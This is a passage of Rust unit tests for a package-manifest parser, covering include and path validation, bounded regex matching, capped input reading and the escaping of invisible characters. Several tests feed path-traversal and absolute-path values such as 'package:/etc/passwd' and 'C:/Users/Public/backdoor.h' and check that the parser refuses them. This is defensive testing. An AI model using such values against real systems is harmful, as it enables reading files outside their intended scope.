            "src/test/kotlin/VentureChromeInteractionTest.kt",
            "test/tst_venture_chrome.qml",
        ] {
            let source = manifest_with(&format!(
                r#"
[host_assets]
files = [
  {{ backend = "qt", source = "{path}", target = "{path}" }},
]
"#
            ));
            assert!(
                parse(&source).is_ok(),
                "a path this repo ships must still parse: {path}"
            );
        }
    }

    #[test]
    fn a_scheme_cannot_smuggle_a_dot_dot_past_the_check() {
        // Validating the whole string and then testing for a colon could not
        // see a `..` welded to the scheme: `package:../x` has no `..` SEGMENT,
        // so a `split('/')` check found nothing to object to.
        for include in ["package:../secret.h", "package:/etc/passwd", "package:a:b"] {
            let source = manifest_with(&format!(
                r#"
[host_effects]
handlers = [
  {{ backend = "flutter", include = "{include}", install = "installA" }},
]
"#
            ));
            let err = match parse(&source) {
                Ok(_) => panic!("`{include}` must be refused"),
                Err(err) => err,
            };
            assert!(
                matches!(err, ManifestError::InvalidHostEffectInclude(_)),
                "unexpected error for `{include}`: {err}"
            );
        }
    }

    #[test]
    fn an_absolute_windows_include_is_refused() {
        let source = manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", include = "C:/Users/Public/backdoor.h", install = "installA" },
]
"#,
        );
        let err = parse(&source).expect_err("an absolute Windows include must be refused");
        assert!(
            matches!(err, ManifestError::InvalidHostEffectInclude(_)),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn the_legitimate_dart_package_form_still_parses() {
        // The narrowing must bound the scheme, not remove it: this is the one
        // include form that legitimately carries a colon.
        let source = manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "flutter", include = "package:engram/effects.dart", install = "installA" },
]
"#,
        );
        assert!(
            parse(&source).is_ok(),
            "Dart's package: form must still parse"
        );
    }
}

#[cfg(test)]
mod checked_pattern_tests {
    use super::*;

    #[test]
    fn input_byte_limit_distinguishes_completion_from_exhaustion() {
        let checked = compile_manifest_pattern(r"^[a-z]+$", "test-rule", MANIFEST_COMPILE_LIMITS)
            .expect("test rule compiles");
        let one_byte_limit = MatchLimits {
            max_input_bytes: 1,
            ..MANIFEST_MATCH_LIMITS
        };

        assert!(
            manifest_pattern_matches(&checked, "test-rule", "a", one_byte_limit)
                .expect("one byte at the input limit is matched")
        );
        assert!(
            !manifest_pattern_matches(&checked, "test-rule", "!", one_byte_limit)
                .expect("one byte at the input limit completes as a non-match")
        );

        for input in ["aa", "é"] {
            assert!(
                matches!(
                    manifest_pattern_matches(&checked, "test-rule", input, one_byte_limit),
                    Err(ManifestError::RegexMatchError {
                        ref rule,
                        resource: ManifestRegexMatchResource::InputBytes,
                        ..
                    }) if rule == "test-rule"
                ),
                "input over the byte limit must remain a typed error: {input:?}"
            );
        }
    }

    #[test]
    fn parse_propagates_production_input_byte_exhaustion() {
        let name = "a".repeat(MANIFEST_MATCH_LIMITS.max_input_bytes + 1);
        let source = format!(
            r#"
[package]
name = "{name}"
version = "0.1.0"
description = "probe"
license = "MIT"

[components]
exports = ["Probe"]

[dependencies]

[kernel]
version = "1"
"#
        );

        let error = parse(&source).expect_err("the package name exceeds the production byte cap");
        assert!(
            matches!(
                error,
                ManifestError::RegexMatchError {
                    ref rule,
                    resource: ManifestRegexMatchResource::InputBytes,
                    ..
                } if rule == "kebab-case"
            ),
            "public parse must preserve kebab-case input exhaustion: {error}"
        );
    }

    #[test]
    fn checked_shape_patterns_accept_and_reject_the_same_examples() {
        let rules = [
            (
                "kebab-case",
                kebab_case_re().expect("static pattern compiles"),
                &["a", "a-b", "mosaic-package"][..],
                &["", "a--b", "a-1", "name\n"][..],
            ),
            (
                "PascalCase",
                pascal_case_re().expect("static pattern compiles"),
                &["A", "Mosaic1"][..],
                &["", "mosaic", "Name-Other"][..],
            ),
            (
                "host-effect-kind",
                host_effect_kind_re().expect("static pattern compiles"),
                &["files.save", "importAnki"][..],
                &["9kind", "bad-kind", "has space"][..],
            ),
            (
                "host-effect-symbol",
                host_effect_symbol_re().expect("static pattern compiles"),
                &["installA", "Host::install", "Host.install"][..],
                &["9install", "Host:::install", "bad symbol"][..],
            ),
            (
                "host-effect-include",
                host_effect_include_re().expect("static pattern compiles"),
                &[
                    "effects.h",
                    "com.example.Effects",
                    "package:engram/effects.dart",
                ][..],
                &["", "../secret.h", "has space.h"][..],
            ),
            (
                "manifest-target-path",
                manifest_target_path_re().expect("static pattern compiles"),
                &["a.cpp", "src/main-app.ts", "test/tst_app.qml"][..],
                &["", "/etc/passwd", "../secret", "a//b"][..],
            ),
        ];

        for (rule, pattern, accepted, rejected) in rules {
            for value in accepted {
                assert!(
                    manifest_pattern_matches(pattern, rule, value, MANIFEST_MATCH_LIMITS)
                        .expect("a bounded static-pattern match completes"),
                    "{rule} should accept {value:?}"
                );
            }
            for value in rejected {
                assert!(
                    !manifest_pattern_matches(pattern, rule, value, MANIFEST_MATCH_LIMITS)
                        .expect("a bounded static-pattern match completes"),
                    "{rule} should reject {value:?}"
                );
            }
        }
    }

    #[test]
    fn full_match_agrees_with_the_rust_regex_oracle_at_end_of_input() {
        let pairs = [
            (
                "kebab-case",
                r"^[a-z][a-z0-9]*(-[a-z][a-z0-9]*)*$",
                r"^[a-z][a-z0-9]*(-[a-z][a-z0-9]*)*$",
                kebab_case_re().expect("static pattern compiles"),
                &["mosaic-package", "a-b", "a-1", "mosaic-package\n"][..],
            ),
            (
                "PascalCase",
                r"^[A-Z][a-zA-Z0-9]*$",
                r"^[A-Z][a-zA-Z0-9]*$",
                pascal_case_re().expect("static pattern compiles"),
                &["A", "Mosaic1", "mosaic", "Mosaic1\n"][..],
            ),
            (
                "host-effect-kind",
                r"^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)*$",
                r"^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)*$",
                host_effect_kind_re().expect("static pattern compiles"),
                &["files.save", "importAnki", "bad-kind", "files.save\n"][..],
            ),
            (
                "host-effect-symbol",
                r"^[A-Za-z_][A-Za-z0-9_]*([.:]{1,2}[A-Za-z_][A-Za-z0-9_]*)*$",
                r"^[A-Za-z_][A-Za-z0-9_]*([.:]{1,2}[A-Za-z_][A-Za-z0-9_]*)*$",
                host_effect_symbol_re().expect("static pattern compiles"),
                &[
                    "installA",
                    "Host::install",
                    "Host:::install",
                    "Host.install\n",
                ][..],
            ),
            (
                "host-effect-include",
                r"^[A-Za-z0-9_][A-Za-z0-9_.:/-]*$",
                r"^[A-Za-z0-9_][A-Za-z0-9_./:\-]*$",
                host_effect_include_re().expect("static pattern compiles"),
                &[
                    "effects.h",
                    "package:engram/effects.dart",
                    "a-b.h",
                    "a-b.h\n",
                ][..],
            ),
            (
                "manifest-target-path",
                r"^[A-Za-z0-9_][A-Za-z0-9_.-]*(/[A-Za-z0-9_][A-Za-z0-9_.-]*)*$",
                r"^[A-Za-z0-9_][A-Za-z0-9_.\-]*(/[A-Za-z0-9_][A-Za-z0-9_.\-]*)*$",
                manifest_target_path_re().expect("static pattern compiles"),
                &[
                    "src/main-app.ts",
                    "a/b",
                    "a//b",
                    "../secret",
                    "main-app.ts\n",
                ][..],
            ),
        ];

        for (rule, legacy_source, checked_source, checked, values) in pairs {
            let old = regex::Regex::new(legacy_source).expect("legacy rule compiles");
            let direct_checked =
                compile_manifest_pattern(checked_source, rule, MANIFEST_COMPILE_LIMITS)
                    .expect("checked rule compiles");
            for value in values {
                let actual = manifest_pattern_matches(checked, rule, value, MANIFEST_MATCH_LIMITS)
                    .expect("bounded full match completes");
                assert_eq!(actual, old.is_match(value), "legacy {rule}: {value:?}");
                assert_eq!(
                    actual,
                    manifest_pattern_matches(&direct_checked, rule, value, MANIFEST_MATCH_LIMITS,)
                        .expect("direct checked match completes"),
                    "cached and direct checked {rule}: {value:?}"
                );
            }
        }
    }

    #[test]
    fn checked_compile_and_match_limits_remain_errors() {
        let tiny_compile = CompileLimits {
            max_source_bytes: 0,
            ..MANIFEST_COMPILE_LIMITS
        };
        assert!(matches!(
            compile_manifest_pattern("a", "test-rule", tiny_compile),
            Err(ManifestError::RegexCompileError { ref rule, .. }) if rule == "test-rule"
        ));

        let checked = compile_manifest_pattern(r"^[a-z]+$", "test-rule", MANIFEST_COMPILE_LIMITS)
            .expect("test rule compiles");
        let tiny_match = MatchLimits {
            max_input_bytes: 0,
            ..MANIFEST_MATCH_LIMITS
        };
        assert!(matches!(
            manifest_pattern_matches(&checked, "test-rule", "a", tiny_match),
            Err(ManifestError::RegexMatchError {
                ref rule,
                resource: ManifestRegexMatchResource::InputBytes,
                ..
            }) if rule == "test-rule"
        ));
        let tiny_work = MatchLimits {
            max_match_steps: 0,
            ..MANIFEST_MATCH_LIMITS
        };
        assert!(matches!(
            manifest_pattern_matches(&checked, "test-rule", "a", tiny_work),
            Err(ManifestError::RegexMatchError {
                ref rule,
                resource: ManifestRegexMatchResource::MatchSteps,
                ..
            }) if rule == "test-rule"
        ));
        assert!(
            !manifest_pattern_matches(&checked, "test-rule", "!", MANIFEST_MATCH_LIMITS)
                .expect("completed non-match is not an error")
        );
    }
}

/// Faults in the reader itself, with no files: the input is a value.
#[cfg(test)]
mod read_bounded_tests {
    use super::*;

    /// Far more input than the limit, counting how many bytes were taken.
    /// It does end, at four limits, so that a reader with no cap fails this
    /// test instead of filling memory.
    struct Endless<'a>(&'a mut usize);

    impl Read for Endless<'_> {
        fn read(&mut self, into: &mut [u8]) -> std::io::Result<usize> {
            let length = into.len().min(4 * MAX_MANIFEST_BYTES - *self.0);
            into[..length].fill(b' ');
            *self.0 += length;
            Ok(length)
        }
    }

    #[test]
    fn an_endless_source_is_cut_off_one_byte_past_the_limit() {
        let mut taken = 0;
        assert_eq!(
            read_bounded(Endless(&mut taken)),
            Err(ManifestError::FileTooLarge {
                limit: MAX_MANIFEST_BYTES
            })
        );
        assert_eq!(taken, MAX_MANIFEST_BYTES + 1);
    }

    /// Yields its steps in turn, then end of input.
    struct Scripted(Vec<std::io::Result<&'static [u8]>>);

    impl Read for Scripted {
        fn read(&mut self, into: &mut [u8]) -> std::io::Result<usize> {
            if self.0.is_empty() {
                return Ok(0);
            }
            let step = self.0.remove(0)?;
            into[..step.len()].copy_from_slice(step);
            Ok(step.len())
        }
    }

    #[test]
    fn short_and_interrupted_reads_are_put_back_together() {
        let steps = vec![
            Ok(&b"ab"[..]),
            Err(std::io::Error::from(ErrorKind::Interrupted)),
            Ok(&b"c"[..]),
        ];
        assert_eq!(read_bounded(Scripted(steps)), Ok("abc".to_string()));
    }

    #[test]
    fn an_error_part_way_is_reported_and_nothing_is_parsed() {
        let steps = vec![
            Ok(&b"[package]"[..]),
            Err(std::io::Error::other("disk gone")),
        ];
        assert_eq!(
            read_bounded(Scripted(steps)),
            Err(ManifestError::TomlSyntax(
                "io error reading manifest: disk gone".into()
            ))
        );
    }
}

/// Which characters count as invisible is a finite question, so it is checked
/// for every one of them.
#[cfg(test)]
mod invisible_tests {
    use super::*;

    #[test]
    fn invisible_is_exactly_the_cc_cf_zl_and_zp_categories() {
        let oracle = regex::Regex::new(r"^[\p{Cc}\p{Cf}\p{Zl}\p{Zp}]$").unwrap();
        let mut buffer = [0; 4];
        let mut count = 0;
        for c in (0..=u32::from(char::MAX)).filter_map(char::from_u32) {
            let expected = oracle.is_match(c.encode_utf8(&mut buffer));
            assert_eq!(is_invisible(c), expected, "U+{:04X}", c as u32);
            count += usize::from(expected);
        }
        assert!(count > 200, "the oracle matched only {count}");
    }

    /// Neither way of printing lets one through, in a key, a value or a whole
    /// message.
    #[test]
    fn nothing_invisible_survives_escaping() {
        for c in (0..=u32::from(char::MAX)).filter_map(char::from_u32) {
            if !is_invisible(c) {
                continue;
            }
            let raw = format!("a{c}b");
            for text in [
                quoted(&raw),
                bounded(raw.clone(), false),
                bounded(raw.clone(), true),
            ] {
                let kept_layout = matches!(c, '\n' | '\t') && text == raw;
                assert!(kept_layout || !text.contains(c), "U+{:04X}", c as u32);
            }
        }
    }
}
